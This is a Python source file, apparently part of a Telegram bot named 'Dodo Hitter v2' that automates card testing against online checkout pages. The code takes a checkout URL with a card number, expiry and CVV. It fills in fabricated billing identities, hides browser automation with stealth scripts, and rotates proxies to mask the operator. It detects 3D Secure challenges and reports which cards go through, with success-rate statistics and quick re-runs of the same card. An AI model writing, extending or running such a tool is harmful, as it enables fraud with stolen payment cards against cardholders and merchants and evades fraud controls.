        if frame != page.main_frame:
            try:
                el = await frame.frame_element()
                if not await el.is_visible():
                    if not include_tiny_frames:
                        continue
                size = await frame.evaluate(
                    "() => { const b = document.body; if (!b) return null; "
                    "const r = b.getBoundingClientRect(); return [r.width, r.height]; }"
                )
                if not include_tiny_frames and (not size or size[0] < 10 or size[1] < 10):
                    continue
            except Exception:
                if not include_tiny_frames:
                    continue
        try:
            t = await frame.inner_text("body")
            if t:
                chunks.append(t)
        except Exception:
            pass
    return "\n".join(chunks)


async def detect_3ds_signals(page: Page) -> Tuple[bool, str]:
    """Strong 3DS detector: frame URLs, page URL, visible challenge text, OTP inputs."""
    reasons = []

    # 1) page URL
    try:
        cur = (page.url or "").lower()
        for h in THREEDS_URL_HINTS:
            if h in cur:
                reasons.append(f"url:{h}")
                break
    except Exception:
        cur = ""

    # 2) any frame URL (including hidden ACS iframes)
    try:
        for frame in page.frames:
            fu = (frame.url or "").lower()
            if not fu or fu in ("about:blank", "about:srcdoc"):
                continue
            for h in THREEDS_URL_HINTS:
                if h in fu:
                    reasons.append(f"frame:{h}")
                    break
    except Exception:
        pass

    # 3) iframe src attributes on DOM
    try:
        srcs = await page.eval_on_selector_all(
            "iframe",
            "els => els.map(e => (e.src || e.getAttribute('src') || '')).filter(Boolean)",
        )
        for s in srcs or []:
            low = str(s).lower()
            for h in THREEDS_URL_HINTS:
                if h in low:
                    reasons.append(f"iframe-src:{h}")
                    break
    except Exception:
        pass

    # 4) visible challenge text (main + visible frames)
    body = (await collect_text(page, include_tiny_frames=False)).lower()
    if body and any(w in body for w in THREEDS_WORDS):
        reasons.append("text")

    # 5) OTP / password style inputs that appear after Pay
    try:
        otp_sels = [
            'input[autocomplete="one-time-code"]',
            'input[name*="otp" i]',
            'input[id*="otp" i]',
            'input[placeholder*="OTP" i]',
            'input[placeholder*="code" i]',
            'input[inputmode="numeric"][maxlength="6"]',
            'input[inputmode="numeric"][maxlength="8"]',
            'input[type="password"]',
        ]
        for sel in otp_sels:
            loc = page.locator(sel)
            n = await loc.count()
            for i in range(min(n, 4)):
                try:
                    if await loc.nth(i).is_visible(timeout=200):
                        reasons.append(f"otp-input:{sel}")
                        break
                except Exception:
                    continue
            if any(r.startswith("otp-input") for r in reasons):
                break
    except Exception:
        pass

    # de-dupe keep order
    seen = set()
    uniq = []
    for r in reasons:
        if r not in seen:
            seen.add(r)
            uniq.append(r)
    return (len(uniq) > 0, ", ".join(uniq[:4]))


async def wait_outcome(page: Page, start_url: str, timeout_s: int = 18, progress=None) -> Tuple[str, str]:
    """
    Outcome priority (never lie):
      1. Explicit DECLINED text
      2. Explicit 3DS signals (URL / iframe / OTP / challenge text)
      3. Explicit SUCCESS text or success redirect
      4. Otherwise UNKNOWN — NEVER treat "pay button gone" alone as SUCCESS
         (that is what caused false SUCCESS on 3DS)
    """
    deadline = time.time() + timeout_s
    grace = time.time() + 5
    confirm_clicked = False
    started = time.time()
    last_ping = 0.0
    saw_3ds = False
    last_3ds_reason = ""
    pay_gone_since = None

    while time.time() < deadline:
        await asyncio.sleep(0.18)
        elapsed = int(time.time() - started)
        if elapsed >= 2 and time.time() - last_ping >= 2:
            last_ping = time.time()
            _p(progress, f"Waiting result ... {elapsed}s")

        body = (await collect_text(page)).lower()
        cur = ""
        try:
            cur = page.url or ""
        except Exception:
            pass

        # --- 3DS FIRST ---
        is_3ds, reason = await detect_3ds_signals(page)
        if is_3ds:
            saw_3ds = True
            last_3ds_reason = reason
            log.info("3DS signal: %s", reason)
            # hold a moment — real ACS pages stay up; frictionless 3DS may auto-resolve
            await asyncio.sleep(0.4)
            still, reason2 = await detect_3ds_signals(page)
            if still:
                return "3DS", f"3D Secure / Authentication required ({reason2 or reason})"
            # signal gone — maybe frictionless success; keep looping for SUCCESS words
            log.info("3DS signal disappeared after hold — watching for final result")

        # decline text
        if body and any(w in body for w in DECLINE_WORDS):
            return "DECLINED", "Declined / payment failed"

        # success text (only explicit words)
        if body and any(w in body for w in SUCCESS_WORDS):
            if not saw_3ds:
                return "SUCCESS", "Payment successful"
            # if we saw 3DS earlier but now success text is here, accept success
            return "SUCCESS", "Payment successful (after 3DS)"

        # confirm / complete buttons (some flows need a second click)
        if not confirm_clicked:
            for sel in (
                'button:has-text("Confirm payment")',
                'button:has-text("Confirm")',
                'button:has-text("Complete payment")',
                'button:has-text("Authorize")',
            ):
                try:
                    loc = page.locator(sel).first
                    if await loc.is_visible(timeout=250):
                        await loc.click(timeout=3000)
                        confirm_clicked = True
                        log.info("confirm clicked -> %s", sel)
                        break
                except Exception:
                    continue

        # success redirect only on clear success path segments
        if cur and cur != start_url:
            low = cur.lower()
            # 3DS redirect already handled above via detect_3ds_signals
            if any(x in low for x in ("/success", "thank", "receipt", "/paid", "order-complete", "payment-complete")):
                return "SUCCESS", "Success redirect"
            # ambiguous "complete/confirm" without success words — do NOT auto-success

        # Track pay-button disappearance but DO NOT treat as SUCCESS alone.
        # This was the false-positive source when 3DS replaced the pay form.
        try:
            visible = await pay_button_visible(page)
        except Exception:
            visible = True
        if not visible:
            if pay_gone_since is None:
                pay_gone_since = time.time()
        else:
            pay_gone_since = None

        # after long wait with pay gone + no 3ds + no decline, still UNKNOWN
        # (caller can screenshot). Prefer honesty over false SUCCESS.
        if (
            pay_gone_since
            and time.time() - pay_gone_since > 8
            and time.time() > grace
            and not saw_3ds
            and body
            and not any(w in body for w in ("processing", "please wait", "verifying", "loading"))
        ):
            # last chance: any soft success phrase
            soft = ("thank you", "approved", "completed", "confirmed")
            if any(w in body for w in soft):
                return "SUCCESS", "Pay form gone + success language"
            # otherwise keep waiting until timeout

    if saw_3ds:
        return "3DS", f"3D Secure likely ({last_3ds_reason or 'timeout'})"
    return "UNKNOWN", "No clear result (pay button state ignored without success proof)"


async def snap(page: Page) -> Optional[str]:
    try:
        buf = await page.screenshot(full_page=False, type="jpeg", quality=55, timeout=4000)
        return base64.b64encode(buf).decode()
    except Exception:
        return None


async def dump_inputs(page: Page, prefix: str = ""):
    if page.is_closed():
        return
    try:
        log.info("=== INPUT DUMP %s ===", prefix)
        inputs = page.locator("input, select, textarea")
        count = await inputs.count()
        log.info("Form elements: %s", count)
        for i in range(min(count, 20)):
            el = inputs.nth(i)
            try:
                if not await el.is_visible(timeout=200):
                    continue
                tag = await el.evaluate("e => e.tagName.toLowerCase()")
                log.info(
                    "  [%s] <%s> type='%s' name='%s' ph='%s' ac='%s'",
                    i, tag,
                    (await el.get_attribute("type") or ""),
                    (await el.get_attribute("name") or ""),
                    (await el.get_attribute("placeholder") or ""),
                    (await el.get_attribute("autocomplete") or ""),
                )
            except Exception:
                continue
        log.info("=== END DUMP ===")
    except Exception as e:
        log.warning("dump failed: %s", e)


# ---------------------------------------------------------------
# ATTEMPT + RETRY
# ---------------------------------------------------------------
PROXY_ERR_HINTS = (
    "ERR_PROXY", "ERR_TUNNEL", "ERR_CONNECTION", "ERR_NAME_NOT_RESOLVED",
    "ERR_INTERNET_DISCONNECTED", "ERR_TIMED_OUT", "NS_ERROR", "Timeout",
)
CRASH_HINTS = (
    "target page, context or browser has been closed",
    "browser has been closed",
    "browser closed",
    "target closed",
    "connection closed",
    "browser crashed",
    "page crashed",
    "has been disconnected",
)


def _looks_like_crash(msg: str) -> bool:
    low = (msg or "").lower()
    return any(h in low for h in CRASH_HINTS)


async def single_attempt(data: Dict[str, str], mode: str, proxy_url: Optional[str], progress=None) -> Dict[str, Any]:
    res: Dict[str, Any] = {
        "status": "ERROR",
        "mode": mode,
        "identity": {},
        "proxy": proxy_url or "direct",
        "snippet": "",
        "error": None,
        "screenshot_b64": None,
        "proxy_latency": None,
        "proxy_failed": False,
        "browser_crashed": False,
        "browser_launch_failed": False,
    }
    pw_proxy = proxy_to_playwright(proxy_url) if proxy_url else None
    browser = None
    try:
        async with async_playwright() as p:
            try:
                browser = await p.chromium.launch(
                    headless=HEADLESS,
                    slow_mo=SLOWMO,
                    timeout=18000,
                    args=[
                        "--disable-blink-features=AutomationControlled",
                        "--no-sandbox",
                        "--disable-dev-shm-usage",
                        "--disable-gpu",
                        "--disable-infobars",
                        "--no-default-browser-check",
                        "--no-first-run",
                        "--window-size=1366,900",
                    ],
                )
            except Exception as e:
                msg = str(e)
                if "Executable doesn't exist" in msg or "playwright install" in msg:
                    res["error"] = "Chromium missing - run: python -m playwright install chromium"
                else:
                    res["error"] = f"browser launch failed: {msg[:180]}"
                res["browser_launch_failed"] = True
                log.error("launch failed: %s", msg[:220])
                return res
            if not browser.is_connected():
                res["error"] = "browser failed to start"
                res["browser_crashed"] = True
                return res
            context = await browser.new_context(
                proxy=pw_proxy,
                viewport={"width": 1366, "height": 900},
                user_agent="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
                locale="en-US",
                timezone_id="America/New_York",
                ignore_https_errors=True,
            )
            await context.add_init_script(STEALTH_JS)
            page = await context.new_page()
            page.set_default_timeout(4500)
            page.set_default_navigation_timeout(14000)

            t0 = time.time()
            try:
                await page.goto(data["url"], wait_until="domcontentloaded", timeout=14000)
            except Exception as e:
                msg = str(e)
                if _looks_like_crash(msg):
                    res["error"] = f"browser crashed on load: {msg[:140]}"
                    res["browser_crashed"] = True
                    return res
                res["error"] = f"page load: {msg[:160]}"
                res["proxy_failed"] = bool(pw_proxy) and any(h in msg for h in PROXY_ERR_HINTS)
                if pw_proxy and not res["proxy_failed"]:
                    res["proxy_failed"] = True
                return res

            res["proxy_latency"] = round(time.time() - t0, 2)
            _p(progress, f"Page loaded in {res['proxy_latency']}s")
            try:
                await page.wait_for_load_state("domcontentloaded", timeout=400)
            except Exception:
                pass
            await asyncio.sleep(0.05)
            await dismiss_overlays(page)

            identity = generate_identity(DEFAULT_COUNTRY)
            if data.get("email"):
                identity["email"] = data["email"]
            res["identity"] = identity

            hint = await detect_mode(page)
            log.info("layout hint=%s requested=%s", hint, mode)
            res["detected_layout"] = hint
            _p(progress, f"Layout detected: {hint} | identity: {identity['full_name']}, {identity['city']}")

            # lock country before anything else
            await force_country_us(page, progress)

            # pick the Card payment method first, then fill the rest
            if hint == "minimal":
                await ensure_card_method_selected(page, progress)

            order = []
            if hint in ("minimal", "two_step"):
                order.append(hint)
            if mode not in order:
                order.append(mode)
            for m in ("minimal", "two_step"):
                if m not in order:
                    order.append(m)

            card_ok = False
            used_mode = mode
            for m in order:
                _p(progress, f"Running {mode_label(m)} flow")
                if m == "two_step":
                    await fill_billing(page, identity, progress)
                    stepped = await click_continue(page, progress)
                    if not stepped:
                        _p(progress, "Continue not clicked, retrying once")
                        stepped = await click_continue(page, progress)
                    if stepped:
                        _p(progress, "Waiting for card/payment step")
                        if not await wait_payment_step(page, timeout_s=2.0):
                            _p(progress, "Payment step not detected, clicking Continue again")
                            await click_continue(page, progress)
                            await wait_payment_step(page, timeout_s=2.0)
                    else:
                        _p(progress, "Continue button not found")
                else:
                    await fill_minimal(page, identity, progress)
                card_ok = await fill_card_fields(page, data, identity, progress)
                used_mode = m
                if card_ok:
                    break
                if page.is_closed():
                    res["error"] = "browser window closed during run"
                    return res
                log.info("card fields missing in %s layout, falling back", m)
                _p(progress, f"No card fields in {mode_label(m)} layout, trying other layout")
                await asyncio.sleep(0.04)

            res["mode"] = used_mode
            if not card_ok:
                res["error"] = "card fields not found in either layout"
                await dump_inputs(page, "no card fields")
                res["screenshot_b64"] = await snap(page)
                return res

            # gateway sometimes rewrites billing country after card entry
            if not await _country_is_us(page):
                await force_country_us(page, progress)
            try:
                await page.keyboard.press("Tab")
            except Exception:
                pass

            # if Pay already enabled, skip slow missing-field scan
            pay_ready = False
            try:
                btn = await find_pay_button(page)
                if btn and not await btn.is_disabled():
                    pay_ready = True
            except Exception:
                pass
            if not pay_ready:
                missing = await missing_required_fields(page)
                if missing:
                    _p(progress, "Refilling: " + ", ".join(missing))
                    if "card" in missing:
                        await fill_card_fields(page, data, identity, progress)
                    if "email" in missing:
                        await fill_email(page, identity)
                    if "name" in missing:
                        await fill_fullname(page, identity)
                    if "zip" in missing:
                        await fill_zip(page, identity)
                    if "cvc" in missing:
                        await fill_cvc(page, data["cvv"])
                    if "expiry" in missing:
                        await fill_expiry(page, data["month"], data["year"])
                    missing = await missing_required_fields(page)
                    if missing:
                        res["error"] = "required fields still empty: " + ", ".join(missing)
                        res["screenshot_b64"] = await snap(page)
                        return res

            log.info("submitting payment")
            submitted = await submit_payment(page, progress)
            if not submitted:
                res["error"] = "pay button click failed"
                res["screenshot_b64"] = await snap(page)
                return res
            status, snippet = await wait_outcome(page, data["url"], progress=progress)
            res["status"] = status
            res["snippet"] = snippet
            log.info("result %s | %s", status, snippet)
            _p(progress, f"Result: {status} | {snippet}")
            res["screenshot_b64"] = await snap(page)
            return res

    except Exception as e:
        msg = str(e)
        if _looks_like_crash(msg):
            log.error("browser crashed: %s", msg[:220])
            res["error"] = f"browser crashed: {msg[:170]}"
            res["browser_crashed"] = True
        else:
            log.exception("attempt failed")
            res["error"] = msg[:200]
            if pw_proxy and not res.get("proxy_latency"):
                res["proxy_failed"] = True
        return res
    finally:
        if browser:
            try:
                if browser.is_connected():
                    await asyncio.wait_for(browser.close(), timeout=15)
            except Exception:
                pass


async def hit_checkout(data: Dict[str, str], mode: str, progress=None) -> Dict[str, Any]:
    attempts = max(1, PROXY_RETRIES)
    last: Optional[Dict[str, Any]] = None
    crash_retries = 0
    i = 0
    while i < attempts:
        proxy_url = PROXIES.next_proxy()
        if proxy_url and PROXY_PREFLIGHT and not PROXIES.is_fresh_alive(proxy_url, 120):
            _p(progress, f"Checking proxy {i + 1}/{attempts}")
            ok, why = await asyncio.to_thread(proxy_preflight, proxy_url)
            if not ok:
                log.warning("proxy preflight failed (%s): %s", why, mask_proxy(proxy_url))
                _p(progress, f"Proxy dead ({why}), rotating")
                PROXIES.mark(proxy_url, False, hard_fail=True)
                last = {
                    "status": "ERROR",
                    "mode": mode,
                    "identity": {},
                    "proxy": proxy_url,
                    "error": f"proxy failed tunnel check: {why}",
                    "snippet": "",
                    "screenshot_b64": None,
                }
                i += 1
                await asyncio.sleep(0.04)
                continue
            _p(progress, f"Proxy tunnel OK | attempt {i + 1}/{attempts}")

        log.info("attempt %s/%s proxy=%s", i + 1, attempts, mask_proxy(proxy_url))
        _p(progress, f"Attempt {i + 1}/{attempts} | proxy: {mask_proxy(proxy_url)}")
        t_start = time.time()
        res = await single_attempt(data, mode, proxy_url, progress)
        res["elapsed"] = round(time.time() - t_start, 1)

        if res.get("browser_crashed"):
            if crash_retries < 1 and not res.get("browser_launch_failed"):
                crash_retries += 1
                log.warning("browser crashed, relaunching once")
                _p(progress, "Chrome crashed, relaunching once")
                last = res
                await asyncio.sleep(0.15)
                continue
            log.error("browser unavailable, giving up")
            return res

        i += 1
        if proxy_url and res.get("proxy_failed"):
            log.warning("proxy failed, rotating: %s", mask_proxy(proxy_url))
            PROXIES.mark(proxy_url, False, hard_fail=True)
            _p(progress, "Proxy failed, rotating to next one")
            last = res
            await asyncio.sleep(0.02)
            continue
        if proxy_url:
            PROXIES.mark(proxy_url, True, res.get("proxy_latency"))
        return res

    if DIRECT_FALLBACK:
        _p(progress, "All proxies failed, trying direct connection")
        log.warning("all proxies failed, direct fallback")
        res = await single_attempt(data, mode, None, progress)
        if res.get("status") != "ERROR":
            return res
        if last is None:
            return res
        last["error"] = f"{last.get('error')}; direct: {res.get('error')}"

    if last is not None:
        last["error"] = last.get("error") or "all proxies failed tunnel check"
        return last
    return {
        "status": "ERROR",
        "mode": mode,
        "identity": {},
        "proxy": "direct",
        "error": "no proxy available and direct attempt failed",
        "snippet": "",
        "screenshot_b64": None,
    }

# ---------------------------------------------------------------
# TELEGRAM BOT
# ---------------------------------------------------------------
bot = telebot.TeleBot(BOT_TOKEN, parse_mode="HTML")
JOBS = ThreadPoolExecutor(max_workers=MAX_WORKERS)

PENDING: Dict[int, Dict[str, Any]] = {}
PENDING_LOCK = threading.Lock()
SEND_LOCK = threading.Lock()
STATS_LOCK = threading.Lock()
STATS = {"jobs": 0, "success": 0, "declined": 0, "3ds": 0, "errors": 0, "unknown": 0}


def safe_send(func, *args, **kwargs):
    with SEND_LOCK:
        try:
            return func(*args, **kwargs)
        except Exception as e:
            log.warning("telegram send failed: %s", e)
            return None


def take_pending(chat_id: int) -> Optional[Dict[str, Any]]:
    with PENDING_LOCK:
        entry = PENDING.pop(chat_id, None)
    if not entry:
        return None
    if time.time() - entry.get("ts", 0) > PENDING_TTL:
        return None
    return entry


def prune_pending():
    now = time.time()
    with PENDING_LOCK:
        dead = [k for k, v in PENDING.items() if now - v.get("ts", 0) > PENDING_TTL]
        for k in dead:
            PENDING.pop(k, None)


def upd_stats(status: str):
    with STATS_LOCK:
        STATS["jobs"] += 1
        if status == "SUCCESS":
            STATS["success"] += 1
        elif status == "DECLINED":
            STATS["declined"] += 1
        elif status == "3DS":
            STATS["3ds"] += 1
        elif status == "UNKNOWN":
            STATS["unknown"] += 1
        else:
            STATS["errors"] += 1


STATUS_ICON = {
    "SUCCESS": "✅",
    "DECLINED": "❌",
    "3DS": "🔐",
    "UNKNOWN": "⚠️",
    "ERROR": "🛑",
}


def progress_bar(done: int, total: int, width: int = 10) -> str:
    total = max(1, int(total or 0))
    done = max(0, min(total, int(done or 0)))
    filled = int(round(width * done / total))
    return "▰" * filled + "▱" * (width - filled)


def status_dot(alive) -> str:
    return {True: "🟢", False: "🔴", None: "⚪"}.get(alive, "⚪")


def format_result(res: Dict[str, Any]) -> str:
    status = str(res.get("status", "ERROR"))
    mode = str(res.get("mode", "?"))
    ident = res.get("identity") or {}
    icon = STATUS_ICON.get(status, "ℹ️")
    head = f"{icon} <b>{escape(status)}</b>"
    if mode and mode != "?":
        head += f"  •  {escape(mode_label(mode))}"
    lines = [head]

    who = []
    if ident.get("full_name"):
        who.append(escape(ident["full_name"]))
    place = ", ".join(x for x in (ident.get("city"), ident.get("state")) if x)
    if place:
        who.append(escape(place))
    if who:
        lines.append("👤 " + " — ".join(who))
    if ident.get("email"):
        lines.append(f"✉️ <code>{escape(ident['email'])}</code>")
    if res.get("card_last4"):
        lines.append(f"💳 <code>•••• {escape(str(res['card_last4']))}</code>")
    if res.get("error"):
        lines.append(f"⚠️ {escape(str(res['error'])[:220])}")
    elif res.get("snippet"):
        lines.append(f"ℹ️ {escape(str(res['snippet'])[:220])}")
    proxy = res.get("proxy") or "direct"
    lat = res.get("proxy_latency")
    suffix = f" • {lat}s" if lat else ""
    lines.append(f"🌐 <code>{escape(mask_proxy(str(proxy))[:70])}</code>{escape(suffix)}")
    if res.get("elapsed"):
        lines.append(f"⏱ {escape(str(res['elapsed']))}s")
    return "\n".join(lines)



def mode_label(mode: str) -> str:
    return {"minimal": "Minimal", "two_step": "Two Step"}.get(mode, mode)


def proxy_panel_text(page: int = 0) -> str:
    s = PROXIES.stats()
    rot = PROXIES.rotating_endpoint()
    pool = list(PROXIES.pool)
    lines = [
        "<b>🌐 Proxy Panel</b>",
        f"{progress_bar(s['alive'], s['total'])}  <b>{s['alive']}/{s['total']}</b> alive",
        f"🟢 {s['alive']}   🔴 {s['dead']}   ⚪ {s['unchecked']}",
        f"mode: <code>{PROXIES.settings.get('mode', 'rotate')}</code>",
    ]
    if rot:
        lines.append(f"rotating: <code>{escape(mask_proxy(rot)[:60])}</code>")
    else:
        lines.append("rotating: <i>none</i>")
    if pool:
        lines.append("")
        lines.append("<b>Top proxies</b>")
        for i, p in enumerate(pool[:5]):
            lat = f"{p['latency']}s" if p.get("latency") else "—"
            lines.append(f"{status_dot(p.get('alive'))} {i + 1}. <code>{escape(mask_proxy(p['url'])[:46])}</code> {lat}")
        if len(pool) > 5:
            lines.append(f"… {len(pool) - 5} more")
    else:
        lines.append("")
        lines.append("Pool is empty. Tap ➕ Add Proxy, or 🔗 Webshare Sync.")
    return "\n".join(lines)


def proxy_list_text(page: int = 0, per: int = 15) -> Tuple[str, int]:
    pool = list(PROXIES.pool)
    total = len(pool)
    pages = max(1, (total + per - 1) // per)
    page = page % pages
    start = page * per
    chunk = pool[start:start + per]
    head = (
        f"<b>📋 Proxy List</b>  {start + 1}-{start + len(chunk)} of {total}"
        if total else "<b>📋 Proxy List</b>\nPool is empty."
    )
    lines = [head]
    for i, p in enumerate(chunk, start=start + 1):
        lat = f"{p['latency']}s" if p.get("latency") else "—"
        pwd = f"   fail={p['fails']}" if p.get("fails") else ""
        lines.append(f"{status_dot(p.get('alive'))} {i:>2}. <code>{escape(mask_proxy(p['url'])[:60])}</code> {lat}{pwd}")
    if pages > 1:
        lines.append(f"\npage {page + 1}/{pages}")
    return "\n".join(lines), pages


def proxy_keyboard(page: int = 0, pages: int = 1) -> InlineKeyboardMarkup:
    kb = InlineKeyboardMarkup()
    kb.row(InlineKeyboardButton("🔍 Check All", callback_data="px:check"),
           InlineKeyboardButton("📋 List", callback_data=f"px:list:{page}"))
    kb.row(InlineKeyboardButton("➕ Add Proxy", callback_data="px:add"),
           InlineKeyboardButton("🔗 Webshare Sync", callback_data="px:ws"))
    kb.row(InlineKeyboardButton("🔄 Toggle Mode", callback_data="px:mode"),
           InlineKeyboardButton("🎯 Rotating", callback_data="px:rot"))
    kb.row(InlineKeyboardButton("🧹 Clear Dead", callback_data="px:dead"),
           InlineKeyboardButton("🗑 Clear All", callback_data="px:clear"))
    kb.row(InlineKeyboardButton("⬅️", callback_data=f"px:panel:{(page - 1) % pages}"),
           InlineKeyboardButton(f"🔄 {page + 1}/{pages}", callback_data=f"px:panel:{page}"),
           InlineKeyboardButton("➡️", callback_data=f"px:panel:{(page + 1) % pages}"))
    return kb


def mode_keyboard() -> InlineKeyboardMarkup:
    kb = InlineKeyboardMarkup()
    kb.row(
        InlineKeyboardButton("🚀 Minimal", callback_data="mode:minimal"),
        InlineKeyboardButton("🚀 Two Step", callback_data="mode:two_step"),
    )
    return kb


def main_menu_keyboard() -> InlineKeyboardMarkup:
    kb = InlineKeyboardMarkup()
    kb.row(InlineKeyboardButton("🚀 New Hit", callback_data="menu:new"),
           InlineKeyboardButton("🌐 Proxies", callback_data="menu:px"))
    kb.row(InlineKeyboardButton("📊 Stats", callback_data="menu:stats"),
           InlineKeyboardButton("❓ Help", callback_data="menu:help"))
    return kb



# -- job runner --------------------------------------------------
def run_job(chat_id: int, data: Dict[str, str], mode: str):
    last4 = data["card"][-4:]
    status_msg = safe_send(
        bot.send_message,
        chat_id,
        f"🚀 <b>{escape(mode_label(mode))}</b> • 💳 ****{escape(last4)}\n"
        f"{progress_bar(0, 8)}  starting…",
    )
    msg_id = status_msg.message_id if status_msg else None
    state = {"t": 0.0, "step": 0, "start": time.time()}

    def progress(text: str):
        if not msg_id:
            return
        now = time.time()
        if now - state["t"] < 0.35:
            return
        state["t"] = now
        state["step"] = min(8, state["step"] + 1)
        elapsed = now - state["start"]
        body = (
            f"🚀 <b>{escape(mode_label(mode))}</b> • 💳 ****{escape(last4)}\n"
            f"⏱ {elapsed:.1f}s  {progress_bar(state['step'], 8)}\n"
            f"{escape(text)}"
        )
        safe_send(bot.edit_message_text, body, chat_id, msg_id)

    def work() -> Dict[str, Any]:
        try:
            res = asyncio.run(hit_checkout(data, mode, progress))
        except Exception as e:
            log.exception("job crashed")
            res = {
                "status": "ERROR",
                "mode": mode,
                "identity": {},
                "proxy": "direct",
                "error": str(e)[:200],
                "snippet": "",
                "screenshot_b64": None,
            }
        res["card_last4"] = last4
        return res

    fut = JOBS.submit(work)
    fut.add_done_callback(lambda f: finish_job(chat_id, msg_id, f, data))


def finish_job(chat_id: int, msg_id: Optional[int], fut, data: Optional[Dict[str, str]] = None):
    try:
        res = fut.result()
    except Exception as e:
        res = {"status": "ERROR", "mode": "?", "identity": {}, "proxy": "direct", "error": str(e)[:200]}
    upd_stats(res.get("status", "ERROR"))
    text = format_result(res)

    if data:
        # keep the card around so the result buttons can re-run instantly
        with PENDING_LOCK:
            PENDING[chat_id] = {"data": data, "ts": time.time()}
        text += "\n\n<i>tap a layout to run again with the same card</i>"

    markup = mode_keyboard() if data else None
    if msg_id:
        ok = safe_send(bot.edit_message_text, text, chat_id, msg_id, reply_markup=markup)
        if not ok:
            safe_send(bot.send_message, chat_id, text, reply_markup=markup)
    else:
        safe_send(bot.send_message, chat_id, text, reply_markup=markup)


    shot = res.get("screenshot_b64")
    if shot and res.get("status") in ("ERROR", "DECLINED", "UNKNOWN", "3DS"):
        try:
            import io
            img = base64.b64decode(shot)
            safe_send(
                bot.send_photo,
                chat_id,
                io.BytesIO(img),
                caption=f"{res.get('status')} | {res.get('mode')}",
            )
        except Exception:
            pass


# -- handlers ----------------------------------------------------
HELP_TEXT = (
    "<b>🚀 Dodo Hitter v2</b>\n\n"
    "<b>How to use</b>\n"
    "1. Paste one line:\n"
    "   <code>checkout_url | card | mm/yy | cvv</code>\n"
    "2. Tap <b>Minimal</b> or <b>Two Step</b>.\n"
    "3. Watch the live progress, then the final result.\n\n"
    "Chrome opens visible, country is forced to US, card method is\n"
    "picked first, and everything is filled automatically.\n\n"
    "<b>Proxy commands</b>\n"
    "/proxy - panel with buttons\n"
    "/proxy add URL [URL...] - add proxies\n"
    "/proxy list | check | dead | clear | mode\n"
    "/webshare KEY - import Webshare list\n"
    "/rot URL | /rot off - rotating endpoint\n\n"
    "<b>Other</b>\n"
    "/stats - session stats\n"
    "/cancel - drop the pending card\n\n"
    "<b>Speed knobs</b>\n"
    "DODO_HEADLESS=1 hide Chrome  •  DODO_SLOWMO=0 actions\n"
    "DODO_WORKERS=2 parallel  •  DODO_RETRIES=5 proxy attempts\n"
    "DODO_DIRECT_FALLBACK=1 use direct if every proxy fails"
)


def stats_text() -> str:
    with STATS_LOCK:
        s = dict(STATS)
    done = s["success"] + s["declined"] + s["3ds"] + s["unknown"] + s["errors"]
    rate = f"{100 * s['success'] / done:.0f}%" if done else "—"
    return (
        "<b>📊 Session Stats</b>\n"
        f"jobs: <b>{s['jobs']}</b>   success rate: <b>{rate}</b>\n\n"
        f"✅ success: {s['success']}\n"
        f"❌ declined: {s['declined']}\n"
        f"🔐 3DS: {s['3ds']}\n"
        f"⚠️ unknown: {s['unknown']}\n"
        f"🛑 errors: {s['errors']}"
    )


@bot.message_handler(commands=["start", "help", "menu"])
def cmd_start(message: Message):
    safe_send(
        bot.reply_to,
        message,
        HELP_TEXT,
        reply_markup=main_menu_keyboard(),
    )


@bot.message_handler(commands=["proxy"])
def cmd_proxy(message: Message):
    parts = (message.text or "").split(maxsplit=1)
    if len(parts) == 1:
        text, _pages = proxy_list_text(0)
        safe_send(bot.reply_to, message, proxy_panel_text(), reply_markup=proxy_keyboard())
        return
    action = parts[1].strip()
    if action.startswith("add "):
        chunk = action[4:].strip()
        urls = [x.strip() for x in re.split(r"[\s,]+", chunk) if x.strip()]
        added, dup, bad = PROXIES.add_many(urls)
        safe_send(bot.reply_to, message, f"added={added} dup={dup} bad={bad}\n\n{proxy_panel_text()}", reply_markup=proxy_keyboard())
    elif action == "list":
        text, pages = proxy_list_text(0)
        safe_send(bot.reply_to, message, text, reply_markup=proxy_keyboard(0, pages))
    elif action == "check":
        safe_send(bot.reply_to, message, "🔍 Starting health check ...")
        threading.Thread(target=run_health_check, args=(message.chat.id, None), daemon=True).start()
    elif action == "clear":
        PROXIES.clear()
        safe_send(bot.reply_to, message, "Pool cleared.", reply_markup=proxy_keyboard())
    elif action == "dead":
        n = PROXIES.clear_dead()
        safe_send(bot.reply_to, message, f"Removed {n} dead proxies.\n\n{proxy_panel_text()}", reply_markup=proxy_keyboard())
    elif action == "mode":
        cur = PROXIES.settings.get("mode", "rotate")
        nxt = "random" if cur == "rotate" else "rotate"
        PROXIES.set_mode(nxt)
        safe_send(bot.reply_to, message, f"Mode -> {nxt}\n\n{proxy_panel_text()}", reply_markup=proxy_keyboard())
    else:
        safe_send(bot.reply_to, message, "usage: /proxy [add URL | list | check | clear | dead | mode]")


@bot.message_handler(commands=["webshare"])
def cmd_webshare(message: Message):
    parts = (message.text or "").split(maxsplit=1)
    if len(parts) < 2:
        safe_send(bot.reply_to, message, "usage: /webshare API_KEY")
        return
    key = parts[1].strip()
    with PROXIES._lock:
        PROXIES.settings["webshare_key"] = key
        PROXIES._save_settings()
    safe_send(bot.reply_to, message, "🔗 Syncing Webshare list ...")
    threading.Thread(target=run_webshare_sync, args=(message.chat.id, key), daemon=True).start()


@bot.message_handler(commands=["rot"])
def cmd_rot(message: Message):
    parts = (message.text or "").split(maxsplit=1)
    if len(parts) < 2:
        safe_send(bot.reply_to, message, f"rotating: <code>{escape(PROXIES.rotating_endpoint() or 'off')}</code>")
        return
    arg = parts[1].strip()
    if arg in ("off", "none", "clear"):
        PROXIES.set_rotating_endpoint(None)
        safe_send(bot.reply_to, message, "Rotating endpoint cleared.", reply_markup=proxy_keyboard())
    else:
        PROXIES.set_rotating_endpoint(arg)
        if not PROXIES.rotating_endpoint():
            safe_send(bot.reply_to, message, "Bad proxy format.")
        else:
            safe_send(bot.reply_to, message, f"Rotating endpoint set: <code>{escape(mask_proxy(PROXIES.rotating_endpoint()))}</code>", reply_markup=proxy_keyboard())


@bot.message_handler(commands=["stats"])
def cmd_stats(message: Message):
    safe_send(bot.reply_to, message, stats_text(), reply_markup=main_menu_keyboard())


@bot.message_handler(commands=["cancel"])
def cmd_cancel(message: Message):
    with PENDING_LOCK:
        had = PENDING.pop(message.chat.id, None) is not None
    safe_send(bot.reply_to, message, "Pending card dropped." if had else "Nothing pending.")


def run_health_check(chat_id: int, msg_id: Optional[int]):
    started = time.time()
    last = {"t": 0.0}

    def progress(done: int, total: int):
        now = time.time()
        if not msg_id or (now - last["t"] < 1.0 and done != total):
            return
